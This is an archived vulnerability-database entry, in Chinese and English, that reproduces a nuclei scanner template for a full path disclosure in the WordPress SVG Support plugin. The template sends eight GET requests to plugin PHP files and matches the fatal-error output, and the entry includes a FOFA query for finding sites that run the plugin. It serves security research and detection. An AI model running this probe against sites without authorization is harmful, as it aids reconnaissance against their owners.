---
title: 'wp-svg-support-fpd: WordPress SVG Support - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress SVG Support
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-svg-support-fpd.yaml
biupoc_url: https://poc.biu.life/ti/sOxuQ3HgO5v6joIS8wjOEXWUgNP65JR4zwRbYE1AwxbEr66WTN9P6cuCpZ34b_9WkBVkpU4ChurYEE2_X7ZiOoMaukD33afTPHyoPDXF3KeChsYW
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-svg-support-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20380803501
---

# wp-svg-support-fpd: WordPress SVG Support - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sOxuQ3HgO5v6joIS8wjOEXWUgNP65JR4zwRbYE1AwxbEr66WTN9P6cuCpZ34b_9WkBVkpU4ChurYEE2_X7ZiOoMaukD33afTPHyoPDXF3KeChsYW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress SVG Support
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress SVG Support plugin was detected to have publicly accessible PHP files without ABSPATH protection, which exposed sensitive server path information. Direct access to vendor/composer files triggered PHP fatal errors that revealed the full WordPress filesystem path.

## PoC

```yaml
id: wp-svg-support-fpd

info:
  name: WordPress SVG Support - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The WordPress SVG Support plugin was detected to have publicly accessible PHP files without ABSPATH protection, which exposed sensitive server path information. Direct access to vendor/composer files triggered PHP fatal errors that revealed the full WordPress filesystem path.
  reference:
    - https://wordpress.org/plugins/svg-support/
  metadata:
    max-request: 8
    fofa-query: body="/wp-content/plugins/svg-support/"
  tags: wordpress,fpd,disclosure,wp,wp-plugin,svg-support,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/svg-support/vendor/composer/InstalledVersions.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/vendor/autoload.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/vendor/composer/autoload_real.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/vendor/composer/ClassLoader.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/vendor/composer/autoload_static.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/svg-support.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/functions/mime-types.php"
      - "{{BaseURL}}/wp-content/plugins/svg-support/includes/svg-tags.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "svg-support")'
        condition: and
# digest: 4a0a0047304502205182f868a7bf7b2998ec8dd4773ecf625bde79b441c90029adabe3c5c2256fc00221009e8e64d116d450daafde51e5b67702933f7c624c7c19de8d63a8410cd72a9260:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-svg-support-fpd-wordpress-svg-support-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-svg-support-fpd-wordpress-svg-support-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-svg-support-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-svg-support-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20380803501
